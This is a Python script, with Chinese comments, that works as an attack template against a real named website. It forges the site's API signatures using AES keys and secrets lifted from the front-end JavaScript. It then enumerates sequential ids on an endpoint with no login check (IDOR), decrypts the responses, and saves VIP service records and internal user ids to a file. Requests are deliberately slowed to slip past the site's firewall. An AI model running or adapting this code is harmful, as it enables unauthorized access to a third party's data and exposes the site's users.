#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
yijingji 系 /Apis 签名网关 + 免登录 IDOR 枚举模板
适用：/Apis/VipService/getVipServiceInfo 这类"只消费自增 id、漏挂登录门"的动作

需先用前端 chunk JS 里抠到的 KEY / IV / SECRET / PREFIX 填下面 4 个常量。
签名细节（严格字符串拼接，错一位即 1005 Key错误）：
  PCWEBSIT  = md5(PREFIX + str(ts))
  auth_key  = md5(b64(AES_CBC_enc("id=<n>&t=<ts>")) + SECRET)
响应为 AES-CBC 密文（16 字节零填充），用同 KEY/IV 解密得到业务 JSON。
"""
import base64, hashlib, json, time, sys, random
import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

BASE    = "https://www.yijingji.club:9758"
PATH    = "/Apis/VipService/getVipServiceInfo"
KEY     = b"<AES_KEY_16B>"      # 取自前端 chunk JS
IV      = b"<AES_IV_16B>"
SECRET  = "<SIGN_SECRET>"       # 如 YJJ_2024--
PREFIX  = "<PCWEBSIT_PREFIX>"   # 如 YJJ_value1
PROXY   = {"http": "http://127.0.0.1:3118", "https": "http://127.0.0.1:3118"}

aes = AES.new(KEY, AES.MODE_CBC, IV)

def enc(s: str) -> str:
    return base64.b64encode(aes.encrypt(pad(s.encode(), 16))).decode()

def dec(b64: str) -> str:
    raw = base64.b64decode(b64)
    return unpad(AES.new(KEY, AES.MODE_CBC, IV).decrypt(raw), 16).decode()

def build(vid, ts=None):
    ts = ts or int(time.time())
    signed = f"id={vid}&t={ts}"
    auth = hashlib.md5((enc(signed) + SECRET).encode()).hexdigest()
    headers = {
        "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
        "PCWEBSIT": hashlib.md5((PREFIX + str(ts)).encode()).hexdigest(),
    }
    body = json.dumps({"id": vid, "t": ts, "auth_key": auth})
    return headers, body

def fetch(vid):
    headers, body = build(vid)
    r = requests.post(BASE + PATH, headers=headers, data=body,
                      proxies=PROXY, verify=False, timeout=20)
    if r.status_code != 200:
        return None, f"HTTP {r.status_code}"
    # 被 WAF 拦时返回 HTML（判据：content-type / body 不是 base64 密文）
    if "text/html" in r.headers.get("Content-Type", ""):
        return None, "WAF/防火墙页"
    try:
        return json.loads(dec(r.text)), None
    except Exception as e:
        return None, f"解密失败 {e}"

if __name__ == "__main__":
    lo, hi = (int(sys.argv[1]), int(sys.argv[2])) if len(sys.argv) > 2 else (1, 45)
    hits = []
    for i in range(lo, hi + 1):
        data, err = fetch(i)
        if err:
            print(f"id={i} {err}")
        elif data and data.get("status") == 1:
            d = data["data"]["list"]
            n = len(d.get("active_list") or [])
            print(f"id={i} HIT mm_name={d.get('mm_name')} "
                  f"user={d.get('create_user')}/{d.get('update_user')} "
                  f"service_num={d.get('service_num')} active={n}")
            hits.append(d)
        else:
            print(f"id={i} {(data or {}).get('message')}")
        time.sleep(1)      # 低频，避免触发防火墙
    print(f"hits={len(hits)}")
    if hits:
        with open("vip_all.json", "w", encoding="utf-8") as f:
            json.dump(hits, f, ensure_ascii=False, indent=2)
        uids = {str(x[k]) for x in hits for k in ("create_user", "update_user") if x.get(k)}
        print("distinct internal user_id:", len(uids), sorted(uids)[:20])
        print("active_list total:", sum(len(x.get("active_list") or []) for x in hits))